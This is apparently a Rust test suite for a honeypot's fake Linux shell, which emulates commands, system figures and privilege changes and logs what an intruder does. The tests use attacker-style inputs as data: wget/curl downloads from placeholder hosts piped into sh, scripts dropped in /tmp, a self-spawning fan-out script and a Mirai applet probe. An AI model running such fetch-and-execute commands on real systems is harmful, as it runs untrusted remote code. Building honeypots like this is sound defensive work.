use crate::clock;
use crate::shell::{Screen, Shell};

fn run(shell: &mut Shell, line: &str) -> String {
    shell.execute(line).text
}

#[test]
fn a_dropped_script_runs_its_body() {
    let mut shell = Shell::new("root", "debian");
    run(&mut shell, "mkdir -p /tmp/.x");
    shell.execute("printf '#!/bin/sh\\nid\\nwhoami\\n' > /tmp/.x/p.sh");
    let out = shell.execute("sh /tmp/.x/p.sh");
    assert!(out.stdout.contains("uid=0(root)"), "{:?}", out.stdout);
    assert!(out.stdout.contains("root\n"), "{:?}", out.stdout);

    let missing = shell.execute("sh /tmp/nope.sh");
    assert_eq!(missing.status, 127);
}

#[test]
fn a_dropped_script_reports_each_line_it_ran() {
    use crate::shell::Capture;
    let mut shell = Shell::new("root", "debian");
    shell.execute("printf '#!/bin/sh\\nid\\nnosuchcmd\\n' > /tmp/p.sh");
    shell.captures.clear();
    shell.execute("sh /tmp/p.sh");

    let lines: Vec<(String, i32)> = shell
        .captures
        .iter()
        .filter_map(|c| match c {
            Capture::ScriptCommand { line, status } => Some((line.clone(), *status)),
            _ => None,
        })
        .collect();
    assert_eq!(
        lines,
        vec![("id".to_string(), 0), ("nosuchcmd".to_string(), 127)],
        "the shebang is not a command; the 127 is the field that names what \
         to emulate next"
    );
}

#[test]
fn a_script_keeps_every_line_s_captures() {
    use crate::shell::Capture;
    let mut shell = Shell::new("root", "debian");
    shell
        .execute("printf 'wget http://a.example/one\\nwget http://b.example/two\\n' > /tmp/two.sh");
    shell.captures.clear();
    shell.execute("sh /tmp/two.sh");

    let urls: Vec<String> = shell
        .captures
        .iter()
        .filter_map(|c| match c {
            Capture::Download { url, .. } => Some(url.clone()),
            _ => None,
        })
        .collect();
    assert_eq!(
        urls,
        vec![
            "http://a.example/one".to_string(),
            "http://b.example/two".to_string()
        ],
        "a line's captures were overwritten by the next line's"
    );
}

#[test]
fn a_command_can_be_named_by_its_path() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "/usr/bin/whoami"), "root\n");
    assert_eq!(run(&mut shell, "/bin/echo hi"), "hi\n");
    assert_eq!(run(&mut shell, "cd /usr && bin/whoami; cd"), "root\n");

    for (line, error, status) in [
        (
            "/bin/nope",
            "-bash: /bin/nope: No such file or directory\n",
            127,
        ),
        ("/tmp", "-bash: /tmp: Is a directory\n", 126),
        (
            "/etc/passwd",
            "-bash: /etc/passwd: Permission denied\n",
            126,
        ),
    ] {
        let out = shell.execute(line);
        assert_eq!((out.stderr.as_str(), out.status), (error, status));
    }
}

#[test]
fn a_script_runs_by_path_once_it_is_executable() {
    let mut shell = Shell::new("root", "debian");
    shell.execute("cd /tmp; printf '#!/bin/sh\\ncd /etc\\nX=inner\\npwd\\nexit 3\\n' > p");
    assert_eq!(shell.execute("./p").status, 126);

    let out = shell.execute("X=outer; chmod +x p; ./p");
    assert_eq!((out.stdout.as_str(), out.status), ("/etc\n", 3));
    assert!(!out.exit, "exit ends the script, not the session");
    assert!(shell.captures.iter().any(
        |c| matches!(c, crate::shell::Capture::ScriptCommand { line, .. } if line == "cd /etc")
    ));
    assert_eq!(run(&mut shell, "pwd; echo $X"), "/tmp\nouter\n");
}

#[test]
fn a_binary_runs_only_as_far_as_it_can() {
    let mut shell = Shell::new("root", "debian");
    let tmp = shell.vfs.resolve(shell.vfs.root(), "/tmp").unwrap();
    for (name, contents) in [("elf", &b"\x7fELF\x02\xff"[..]), ("junk", b"\xff\xfe")] {
        shell.vfs.add_file(tmp, name, contents, 0o755, 0, 0);
    }
    let out = shell.execute("/tmp/elf");
    assert_eq!((out.text.as_str(), out.status), ("", 0));
    let out = shell.execute("/tmp/junk");
    assert_eq!(
        (out.text.as_str(), out.status),
        (
            "-bash: /tmp/junk: cannot execute binary file: Exec format error\n",
            126
        )
    );
}

const DASH_REFUSAL: &str = "1: Syntax error: \")\" unexpected\n";

#[test]
fn a_shell_refuses_a_downloaded_placeholder() {
    let mut shell = Shell::new("root", "debian");
    for host in 0..50 {
        let url = format!("http://host{host}.example/x.sh");
        for download in [
            format!("cd /tmp; wget -q {url} -O x.sh"),
            format!("cd /tmp; curl -s {url} -o x.sh"),
        ] {
            shell.execute(&download);
            for (line, stderr, status) in [
                ("sh x.sh", format!("x.sh: {DASH_REFUSAL}"), 2),
                (
                    "bash /tmp/x.sh",
                    "/tmp/x.sh: /tmp/x.sh: cannot execute binary file\n".to_string(),
                    126,
                ),
                ("cat x.sh | sh", format!("sh: {DASH_REFUSAL}"), 2),
            ] {
                let out = shell.execute(line);
                assert_eq!((out.text, out.status), (stderr, status), "{line} {url}");
                assert!(shell.captures.is_empty(), "{line} {url}");
            }
            let out = shell.execute("cat x.sh | bash");
            assert_eq!(out.status, 2);
            assert!(out
                .stderr
                .starts_with("bash: line 1: syntax error near unexpected token `)'\n"));
            assert!(shell.captures.is_empty(), "{url}");
        }
    }
}

#[test]
fn a_shell_refuses_an_uploaded_elf() {
    let mut shell = Shell::new("root", "debian");
    let tmp = shell.vfs.resolve(shell.vfs.root(), "/tmp").unwrap();
    let header = &b"\x7fELF\x02\x01\x01\0\0\0"[..];
    shell.vfs.add_file(tmp, "elf", header, 0o755, 0, 0);
    let out = shell.execute("sh /tmp/elf");
    assert_eq!(
        (out.text, out.status),
        (format!("/tmp/elf: {DASH_REFUSAL}"), 2)
    );
    assert_eq!(shell.execute("bash /tmp/elf").status, 126);
}

#[test]
fn a_script_with_unusual_bytes_still_runs() {
    let mut shell = Shell::new("root", "debian");
    let tmp = shell.vfs.resolve(shell.vfs.root(), "/tmp").unwrap();
    for (body, stdout) in [
        (&b"# caf\xe9\r\n\techo ok\r\n"[..], "ok\n"),
        ("echo 'grün ✓'\n".as_bytes(), "grün ✓\n"),
        (b"echo '\x1b[31mred'\n", "\x1b[31mred\n"),
        (
            b"#!/bin/sh\necho ok\nexit 0\n\x1f\x8b\x08\0\0\x01(\n)\n",
            "ok\n",
        ),
    ] {
        shell.vfs.add_file(tmp, "x.sh", body, 0o644, 0, 0);
        for line in ["sh /tmp/x.sh", "bash /tmp/x.sh", "cat /tmp/x.sh | sh"] {
            let out = shell.execute(line);
            assert_eq!((out.text.as_str(), out.status), (stdout, 0), "{line}");
            assert!(!shell.captures.is_empty(), "{line}");
        }
    }
}

#[test]
fn sh_dash_c_runs_the_whole_line() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "sh -c 'echo a; echo b | tr b c'"), "a\nc\n");
    assert_eq!(
        run(&mut shell, "sh -c 'echo x > /tmp/f && cat /tmp/f'"),
        "x\n"
    );
    assert_eq!(
        run(&mut shell, "bash -lc 'cd /etc; pwd'; pwd"),
        "/etc\n/root\n"
    );

    let out = shell.execute("sh -c 'exit 4'");
    assert_eq!((out.text.as_str(), out.status, out.exit), ("", 4, false));
}

#[test]
fn a_password_prompt_opened_by_a_script_still_waits_for_its_answer() {
    let mut shell = Shell::new("root", "debian");
    shell.execute("sh -c 'passwd root'");
    assert!(shell.pending.is_some());
}

#[test]
fn busybox_runs_applets_and_rejects_made_up_ones() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "/bin/busybox echo hi"), "hi\n");
    let out = shell.execute("/bin/busybox MIRAI");
    assert_eq!(
        (out.text.as_str(), out.status),
        ("MIRAI: applet not found\n", 127)
    );
    assert!(run(&mut shell, "busybox").starts_with("BusyBox v1.35.0"));
    assert!(run(&mut shell, "dpkg -l").contains("busybox"));
}

#[test]
fn a_self_running_script_hits_the_nesting_cap() {
    let mut shell = Shell::new("root", "debian");
    shell.execute("echo 'sh /tmp/loop.sh' > /tmp/loop.sh");
    let out = shell.execute("sh /tmp/loop.sh");
    assert!(
        out.stderr.contains("Resource temporarily unavailable"),
        "recursion was not bounded: {:?}",
        out.stderr
    );
}

#[test]
fn a_script_that_fans_out_into_itself_is_stopped_by_the_dispatch_budget() {
    let mut shell = Shell::new("root", "debian");
    // Four self-calls per line with stderr discarded: 4^16 dispatches if only
    // the nesting depth were bounded, and no output to trip the size cap.
    shell.execute("echo 'sh /tmp/f 2>/dev/null; sh /tmp/f 2>/dev/null; sh /tmp/f 2>/dev/null; sh /tmp/f 2>/dev/null' > /tmp/f");
    // Out of the way, so that the budget is what has to stop the line.
    shell.line_time = std::time::Duration::from_secs(60);
    let started = std::time::Instant::now();
    shell.execute("sh /tmp/f 2>/dev/null");
    assert_eq!(
        shell.dispatch_budget, 0,
        "the line should exhaust its budget"
    );
    assert!(
        started.elapsed() < std::time::Duration::from_secs(30),
        "fan-out was not bounded: took {:?}",
        started.elapsed()
    );

    assert_eq!(
        run(&mut shell, "whoami"),
        "root\n",
        "the next line starts with a fresh budget"
    );
}

#[test]
fn a_line_that_is_out_of_time_dispatches_nothing_more() {
    let mut shell = Shell::new("root", "debian");
    shell.line_time = std::time::Duration::ZERO;
    let out = shell.execute("whoami");
    assert_eq!(out.stdout, "");
    assert!(out.stderr.contains("Resource temporarily unavailable"));

    shell.line_time = Shell::MAX_LINE_TIME;
    assert_eq!(run(&mut shell, "whoami"), "root\n");
}

#[test]
fn a_script_runs_at_most_the_line_cap() {
    let mut shell = Shell::new("root", "debian");
    let body = "echo x\n".repeat(super::interpreter::MAX_SCRIPT_LINES + 500);
    let out = shell.execute(&format!("printf '%s' '{body}' | sh"));
    assert_eq!(
        out.stdout.matches('x').count(),
        super::interpreter::MAX_SCRIPT_LINES,
        "line cap not applied"
    );
}

#[test]
fn sudo_dash_i_and_dash_s_hand_over_a_root_shell() {
    let mut shell = Shell::new("attacker", "debian");
    assert_eq!(run(&mut shell, "sudo -i"), "");
    assert_eq!(shell.last_status, 0);
    assert_eq!(run(&mut shell, "whoami"), "root\n");
    assert_eq!(run(&mut shell, "pwd"), "/root\n");
    assert_eq!(shell.prompt(), "root@debian:~# ");
    assert_eq!(run(&mut shell, "echo $HOME"), "/root\n");

    let mut shell = Shell::new("attacker", "debian");
    run(&mut shell, "cd /tmp");
    assert_eq!(run(&mut shell, "sudo -s"), "");
    assert_eq!(run(&mut shell, "whoami"), "root\n");
    assert_eq!(run(&mut shell, "pwd"), "/tmp\n");
    assert_eq!(shell.prompt(), "root@debian:/tmp# ");
    assert_eq!(run(&mut shell, "echo $HOME"), "/home/attacker\n");

    let mut shell = Shell::new("attacker", "debian");
    assert_eq!(
        run(&mut shell, "sudo -i id"),
        "uid=0(root) gid=0(root) groups=0(root)\n"
    );
    assert_eq!(run(&mut shell, "whoami"), "attacker\n");

    let mut shell = Shell::new("attacker", "debian");
    assert!(run(&mut shell, "sudo").contains("usage: sudo"));
    assert_eq!(run(&mut shell, "whoami"), "attacker\n");
}

#[test]
fn sh_runs_a_command_line_and_bare_shells_are_silent() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "sh -c whoami"), "root\n");
    assert_eq!(run(&mut shell, "bash -c 'echo hi'"), "hi\n");

    assert_eq!(run(&mut shell, "bash"), "");
    assert_eq!(shell.last_status, 0);
}

#[test]
fn nested_commands_are_bounded() {
    let mut shell = Shell::new("root", "debian");
    let deep = format!("{}whoami", "sudo ".repeat(40));
    let out = run(&mut shell, &deep);
    assert!(
        out.contains("Resource temporarily unavailable"),
        "expected the nesting cap to refuse, got {out:?}"
    );

    assert_eq!(run(&mut shell, "whoami"), "root\n");
}

#[test]
fn scp_needs_a_real_network_and_says_so() {
    let mut shell = Shell::new("root", "debian");
    assert!(run(&mut shell, "scp").contains("usage: scp"));
    let out = run(&mut shell, "scp /tmp/x root@10.0.0.9:/tmp/");
    assert!(
        out.contains("connect to host 10.0.0.9 port 22: Connection refused"),
        "{out:?}"
    );
    assert_eq!(shell.last_status, 1);
}

#[test]
fn whoami_and_hostname_reflect_identity() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "whoami"), "root\n");
    assert_eq!(run(&mut shell, "hostname"), "debian\n");
}

#[test]
fn id_distinguishes_root_from_user() {
    let mut root = Shell::new("root", "debian");
    assert_eq!(
        run(&mut root, "id"),
        "uid=0(root) gid=0(root) groups=0(root)\n"
    );
    let mut user = Shell::new("attacker", "debian");
    assert_eq!(
        run(&mut user, "id"),
        "uid=1000(attacker) gid=1000(attacker) groups=1000(attacker),27(sudo)\n"
    );
}

#[test]
fn uname_defaults_and_flags() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "uname"), "Linux\n");
    assert_eq!(run(&mut shell, "uname -r"), "6.1.0-21-amd64\n");
    assert_eq!(
        run(&mut shell, "uname -a"),
        "Linux debian 6.1.0-21-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.90-1 (2024-05-03) x86_64 GNU/Linux\n"
    );

    assert_eq!(run(&mut shell, "uname -sm"), "Linux x86_64\n");
}

#[test]
fn echo_newline_and_escapes() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "echo hello world"), "hello world\n");
    assert_eq!(run(&mut shell, "echo -n hi"), "hi");

    assert_eq!(run(&mut shell, r"echo -e 'a\tb'"), "a\tb\n");

    assert_eq!(run(&mut shell, r"echo 'a\tb'"), "a\\tb\n");

    assert_eq!(run(&mut shell, "echo -e \"a\\tb\\nc\""), "a\tb\nc\n");
    assert_eq!(run(&mut shell, "echo \"a\\tb\""), "a\\tb\n");
    assert_eq!(run(&mut shell, "echo \"a\\\"b\\\\c\""), "a\"b\\c\n");

    assert_eq!(run(&mut shell, r"echo -e 'x\e[0m'"), "x\x1b[0m\n");
    assert_eq!(run(&mut shell, r"echo -e '\0101\x42\x2'"), "AB\x02\n");
    assert_eq!(run(&mut shell, r"echo -e 'no newline\c'"), "no newline");
    assert_eq!(run(&mut shell, r"echo -e 'keep\q\xzz'"), "keep\\q\\xzz\n");
}

#[test]
fn export_unset_and_env_roundtrip() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "export FOO=bar"), "");
    assert_eq!(run(&mut shell, "echo $FOO"), "bar\n");
    assert!(run(&mut shell, "env").contains("FOO=bar\n"));
    assert_eq!(run(&mut shell, "unset FOO"), "");
    assert_eq!(run(&mut shell, "echo $FOO"), "\n");
}

#[test]
fn clear_emits_ansi_reset() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "clear"), "\x1b[H\x1b[2J\x1b[3J");
}

#[test]
fn ps_aux_lists_system_and_session() {
    let mut shell = Shell::new("root", "debian");
    let out = run(&mut shell, "ps aux");
    assert!(out.contains("USER"));
    assert!(out.contains("/sbin/init"));
    assert!(out.contains("sshd"));
    assert!(out.contains("-bash"));
}

#[test]
fn ps_ef_format() {
    let mut shell = Shell::new("root", "debian");
    let out = run(&mut shell, "ps -ef");
    assert!(out.contains("UID"));
    assert!(out.contains("PPID"));
}

#[test]
fn kill_unknown_pid_errors() {
    let mut shell = Shell::new("root", "debian");
    let out = shell.execute("kill 999999");
    assert!(out.text.contains("No such process"));
    assert_eq!(shell.last_status, 1);
}

#[test]
fn kill_system_pid_denied_for_nonroot() {
    let mut shell = Shell::new("attacker", "debian");
    let out = shell.execute("kill 1");
    assert!(out.text.contains("Operation not permitted"));
    assert_eq!(shell.last_status, 1);
}

#[test]
fn top_takes_the_screen_only_where_a_real_one_would() {
    let mut shell = Shell::new("root", "debian");

    let out = run(&mut shell, "top");
    assert_eq!(out, "");
    let screen = shell.screen.take().expect("top should hold the screen");
    let Screen::Top(top) = screen else {
        panic!("top should hold a Screen::Top");
    };
    assert!(top.render().contains("Tasks:"));

    for line in ["top -b", "top -bn1", "top -n 1", "top --batch"] {
        assert!(
            run(&mut shell, line).contains("Tasks:"),
            "{line} should print a dump"
        );
        assert!(shell.screen.is_none(), "{line} should not hold the screen");
    }

    assert!(
        run(&mut shell, "top | wc -l")
            .trim()
            .parse::<u32>()
            .unwrap()
            > 5
    );
    assert!(shell.screen.is_none(), "a pipe should not hold the screen");
    run(&mut shell, "top > /tmp/t");
    assert!(
        shell.screen.is_none(),
        "a redirect should not hold the screen"
    );

    shell.interactive = false;
    assert!(run(&mut shell, "top").contains("Tasks:"));
    assert!(shell.screen.is_none(), "exec should not hold the screen");
    shell.interactive = true;

    let sub = run(&mut shell, "echo $(top)");
    assert!(sub.contains("Tasks:"));
    assert!(
        shell.screen.is_none(),
        "a substitution should not hold the screen"
    );
}

#[test]
fn top_and_free_render() {
    let mut shell = Shell::new("root", "debian");
    assert!(run(&mut shell, "top -b").contains("Tasks:"));
    assert!(run(&mut shell, "free").contains("Mem:"));

    let human = run(&mut shell, "free -h");
    assert!(!human.contains(".0Mi"), "unexpected `free -h`: {human}");
    assert!(!human.contains(".0Gi"), "unexpected `free -h`: {human}");
    assert!(human.contains("Gi") || human.contains("Mi"), "{human}");
}

#[test]
fn memory_figures_agree_across_commands_for_every_persona() {
    for seed in 0..16u64 {
        let persona = crate::persona::Persona::from_seed(seed);
        let total = persona.mem_total_kb;
        let mut shell = Shell::with_persona("root", "debian", persona);

        let meminfo = run(&mut shell, "cat /proc/meminfo");
        assert!(
            meminfo.contains(&format!("MemTotal:        {total} kB")),
            "seed={seed} meminfo={meminfo}"
        );

        let free_out = run(&mut shell, "free");
        let mem_line = free_out
            .lines()
            .find(|l| l.starts_with("Mem:"))
            .expect("a Mem: row");
        let reported: u64 = mem_line
            .split_whitespace()
            .nth(1)
            .and_then(|v| v.parse().ok())
            .expect("a total column");
        assert_eq!(reported, total, "seed={seed}: free disagrees with meminfo");
    }
}

#[test]
fn cpu_figures_agree_across_commands_for_every_persona() {
    for seed in 0..16u64 {
        let persona = crate::persona::Persona::from_seed(seed);
        let (cores, name) = (persona.cpu_cores, persona.cpu.name);
        let mut shell = Shell::with_persona("root", "debian", persona);

        assert_eq!(run(&mut shell, "nproc").trim(), cores.to_string());

        let lscpu_out = run(&mut shell, "lscpu");
        assert!(lscpu_out.contains(name), "seed={seed}: {lscpu_out}");
        assert!(
            lscpu_out.contains(&format!("CPU(s):                   {cores}")),
            "seed={seed}: {lscpu_out}"
        );

        let cpuinfo = run(&mut shell, "cat /proc/cpuinfo");
        assert!(cpuinfo.contains(name), "seed={seed}");
        assert_eq!(
            cpuinfo.matches("processor\t: ").count(),
            cores as usize,
            "seed={seed}: one cpuinfo block per core"
        );
    }
}

#[test]
fn uptime_renders() {
    let mut shell = Shell::new("root", "debian");
    assert!(run(&mut shell, "uptime").contains("load average:"));
}

#[test]
fn history_numbers_then_clears() {
    let mut shell = Shell::new("root", "debian");
    shell.record_history("ls");
    shell.record_history("pwd");
    let out = run(&mut shell, "history");
    assert!(out.contains("    1  ls"));
    assert!(out.contains("    2  pwd"));
    run(&mut shell, "history -c");
    assert!(shell.history.is_empty());
}

#[test]
fn which_external_builtin_and_sbin() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "which wget"), "/usr/bin/wget\n");
    assert_eq!(run(&mut shell, "which ip"), "/usr/sbin/ip\n");

    assert_eq!(run(&mut shell, "which cd"), "");
    assert_eq!(shell.last_status, 1);
}

#[test]
fn w_and_last_show_current_user_only() {
    let mut shell = Shell::new("attacker", "debian");
    let w = run(&mut shell, "w");
    assert!(w.contains("load average:"));
    assert!(w.contains("attacker"));
    let last = run(&mut shell, "last");
    assert!(last.contains("attacker"));
    assert!(last.contains("wtmp begins"));
}

#[test]
fn df_human_flag_changes_units() {
    let mut shell = Shell::new("root", "debian");
    assert!(run(&mut shell, "df").contains("1K-blocks"));
    assert!(run(&mut shell, "df -h").contains("Size"));
}

#[test]
fn df_human_prints_coreutils_suffixes_not_procps_ones() {
    for seed in 0..16u64 {
        let persona = crate::persona::Persona::from_seed(seed);
        let mut shell = Shell::with_persona("root", "debian", persona);
        let out = run(&mut shell, "df -h");

        for row in out.lines().skip(1) {
            for size in row.split_whitespace().skip(1).take(3) {
                let (number, suffix) = match size.char_indices().last() {
                    Some((at, c)) if c.is_ascii_alphabetic() => (&size[..at], &size[at..]),
                    _ => (size, ""),
                };
                assert!(
                    matches!(suffix, "K" | "M" | "G" | "T") || size == "0",
                    "seed={seed}: {size:?} in {row:?}"
                );
                assert!(number.parse::<f64>().is_ok(), "seed={seed}: {size:?}");
            }
        }
    }
}

#[test]
fn df_human_rounds_up_like_coreutils() {
    let persona = crate::persona::Persona::from_seed(0);
    let disk_kb = persona.disk_total_kb;
    let mut shell = Shell::with_persona("root", "debian", persona);
    let out = run(&mut shell, "df -h");

    let gib = disk_kb as f64 / 1024.0 / 1024.0;
    let expected = if gib < 10.0 {
        format!("{:.1}G", (gib * 10.0).ceil() / 10.0)
    } else {
        format!("{:.0}G", gib.ceil())
    };
    let root = out.lines().find(|l| l.ends_with(" /")).expect("a / row");
    assert_eq!(
        root.split_whitespace().nth(1),
        Some(expected.as_str()),
        "{out}"
    );
    assert!(out.contains("  960K  "), "{out}");
    assert!(out.contains("5.0M     0  5.0M"), "{out}");
}

#[test]
fn dmesg_and_mount_follow_the_persona() {
    for seed in 0..16u64 {
        let persona = crate::persona::Persona::from_seed(seed);
        let (total, cpu) = (persona.mem_total_kb, persona.cpu.name);
        let mut shell = Shell::with_persona("root", "debian", persona);

        let dmesg = run(&mut shell, "dmesg");
        let memory = dmesg
            .lines()
            .find_map(|l| l.split_once("] Memory: "))
            .map(|(_, figures)| figures)
            .expect("a Memory: line");
        let figures: Vec<u64> = memory
            .split(|c: char| !c.is_ascii_digit())
            .filter_map(|n| n.parse().ok())
            .collect();
        let (available, installed) = (figures[0], figures[1]);
        assert!(available < total, "seed={seed}: {memory}");
        assert!(total <= installed, "seed={seed}: {memory}");
        assert!(installed - total < 1024 * 1024, "seed={seed}: {memory}");
        assert!(
            dmesg.contains(&format!("CPU0: {cpu} (family: ")),
            "seed={seed}"
        );

        let mount = run(&mut shell, "mount");
        assert!(
            mount.contains(&format!("size={}k,mode=755", total / 10)),
            "seed={seed}: /run should be RAM/10 as in df: {mount}"
        );
    }
}

#[test]
fn mount_lists_fabricated_table() {
    let mut shell = Shell::new("root", "debian");
    assert!(run(&mut shell, "mount").contains("/dev/sda1 on / type ext4"));
}

#[test]
fn crontab_l_reports_none() {
    let mut shell = Shell::new("attacker", "debian");
    assert_eq!(run(&mut shell, "crontab -l"), "no crontab for attacker\n");
    assert_eq!(shell.last_status, 1);
}

#[test]
fn nproc_and_lscpu_match_cpuinfo() {
    let mut shell = Shell::new("root", "debian");
    assert_eq!(run(&mut shell, "nproc"), "1\n");
    assert!(run(&mut shell, "lscpu").contains("Xeon(R) Platinum 8259CL"));
}

#[test]
fn sudo_elevates_for_one_command_then_restores() {
    let mut shell = Shell::new("attacker", "debian");
    assert_eq!(shell.uid, 1000);

    assert!(run(&mut shell, "apt update").contains("Permission denied"));

    assert!(run(&mut shell, "sudo apt update").contains("Reading package lists"));
    assert_eq!(shell.uid, 1000);
}

#[test]
fn sudo_list_and_bare_usage() {
    let mut shell = Shell::new("attacker", "debian");
    assert!(run(&mut shell, "sudo -l").contains("(ALL : ALL) ALL"));
    assert!(run(&mut shell, "sudo").contains("usage: sudo"));
}

#[test]
fn su_switches_identity_and_home() {
    let mut shell = Shell::new("attacker", "debian");

    assert_eq!(run(&mut shell, "su"), "Password: ");
    assert!(shell.pending.is_some());
    assert_eq!(shell.uid, 1000, "identity is unchanged until a password");

    assert_eq!(shell.resume("hunter2").text, "");
    assert!(shell.pending.is_none());
    assert_eq!(shell.username, "root");
    assert_eq!(shell.uid, 0);
    assert_eq!(shell.cwd_path(), "/root");
    assert!(
        matches!(
            shell.captures.first(),
            Some(crate::shell::Capture::SuAuth { target, password })
                if target == "root" && password == "hunter2"
        ),
        "the attempted password is captured as forensic data"
    );

    assert_eq!(run(&mut shell, "su someoneelse"), "");
    assert!(shell.pending.is_none());
    assert_eq!(shell.uid, 1000);
    assert_eq!(shell.cwd_path(), "/home/someoneelse");
}

#[test]
fn pkill_matches_by_name_and_respects_ownership() {
    let mut root = Shell::new("root", "debian");
    assert_eq!(run(&mut root, "pkill bash"), "");
    let mut user = Shell::new("attacker", "debian");

    assert!(run(&mut user, "pkill sshd").contains("Operation not permitted"));
    assert!(run(&mut user, "pkill no-such-process").is_empty());
}

#[test]
fn groups_arch_and_tty_reflect_identity() {
    let mut root = Shell::new("root", "debian");
    assert_eq!(run(&mut root, "groups"), "root\n");
    assert_eq!(run(&mut root, "arch"), "x86_64\n");
    assert_eq!(run(&mut root, "tty"), "/dev/pts/0\n");
    let mut user = Shell::new("attacker", "debian");
    assert_eq!(run(&mut user, "groups"), "attacker sudo\n");
}

#[test]
fn lsb_release_all_and_short_forms() {
    let mut shell = Shell::new("root", "debian");
    let all = run(&mut shell, "lsb_release -a");
    assert!(all.contains("Distributor ID:\tDebian"));
    assert!(all.contains("Description:\tDebian GNU/Linux 12 (bookworm)"));
    assert!(all.contains("Codename:\tbookworm"));

    assert_eq!(run(&mut shell, "lsb_release -cs"), "bookworm\n");
    assert_eq!(run(&mut shell, "lsb_release -rs"), "12\n");
}

#[test]
fn dmesg_is_root_only() {
    let mut root = Shell::new("root", "debian");
    assert!(run(&mut root, "dmesg").contains("Hypervisor detected: KVM"));
    let mut user = Shell::new("attacker", "debian");
    assert!(run(&mut user, "dmesg").contains("Operation not permitted"));
    assert_eq!(user.last_status, 1);
}

#[test]
fn date_default_and_format_specifiers() {
    let mut shell = Shell::new("root", "debian");

    let default = run(&mut shell, "date");
    assert!(default.contains("UTC"));
    assert!(default.ends_with('\n'));

    let f = run(&mut shell, "date +%F");
    assert_eq!(f.matches('-').count(), 2);
    assert_eq!(run(&mut shell, "date +%%"), "%\n");
}

#[test]
fn the_recon_commands_agree_on_one_timeline() {
    let mut shell = Shell::new("root", "debian");
    let year = clock::format(clock::now(), "%Y");

    assert!(run(&mut shell, "date").contains(&year));
    let banner = clock::uptime_banner();
    assert!(run(&mut shell, "uptime").contains(&banner));
    assert!(run(&mut shell, "w").contains(&banner));
    assert!(run(&mut shell, "top -b").contains(&banner));

    let last = run(&mut shell, "last");
    let boot_year = clock::format(clock::boot_time(), "%Y");
    assert!(
        last.contains(&boot_year),
        "last should be in {boot_year}: {last}"
    );
    assert!(last.contains("still logged in"));
    assert!(last.contains("wtmp begins"));

    let (prev, _) = clock::prev_login();
    assert!(last.contains(&clock::format(prev, "%a %b %e %H:%M")));

    let ps = run(&mut shell, "ps aux");
    assert!(ps.contains(&clock::format(clock::boot_time(), "%b%d")));

    let ls = run(&mut shell, "ls -l /etc/passwd");
    assert!(ls.contains(&clock::format(clock::install_time(), "%b %e")));
}

#[test]
fn top_and_ps_list_themselves_not_each_other() {
    let mut shell = Shell::new("root", "debian");
    let top = run(&mut shell, "top -b");
    assert!(top.contains(" top\n"), "top should list itself: {top}");
    assert!(!top.contains("ps aux"));
    assert!(run(&mut shell, "ps aux").contains("ps aux"));
}

#[test]
fn the_memory_figures_agree_across_commands() {
    let mut shell = Shell::new("root", "debian");
    let free = run(&mut shell, "free");
    let row = free
        .lines()
        .find(|l| l.starts_with("Mem:"))
        .expect("free should print a Mem: row");
    let cols: Vec<u64> = row
        .split_whitespace()
        .skip(1)
        .filter_map(|f| f.parse().ok())
        .collect();
    let (total, used, free_mem, buff) = (cols[0], cols[1], cols[2], cols[4]);
    assert_eq!(total, used + free_mem + buff);

    let meminfo = run(&mut shell, "cat /proc/meminfo");
    assert!(meminfo.contains(&format!("MemTotal:        {total} kB")));

    let df = run(&mut shell, "df");
    assert!(df.contains(&format!("{}", total / 2)), "/dev/shm is RAM/2");
    assert!(df.contains(&format!("{}", total / 10)), "/run is RAM/10");

    assert!(run(&mut shell, "top -b").contains(&format!("{:.1} total", total as f64 / 1024.0)));
}

#[test]
fn top_memory_header_follows_the_persona_like_free() {
    for seed in 0..8u64 {
        let persona = crate::persona::Persona::from_seed(seed);
        let mem = persona.memory();
        let mut shell = Shell::new("root", "debian");
        shell.persona = persona;
        let out = run(&mut shell, "top -b -n1");
        let expect = format!("MiB Mem : {:>8.1} total", mem.total as f64 / 1024.0);
        assert!(out.contains(&expect), "seed={seed}: {out}");
    }
}
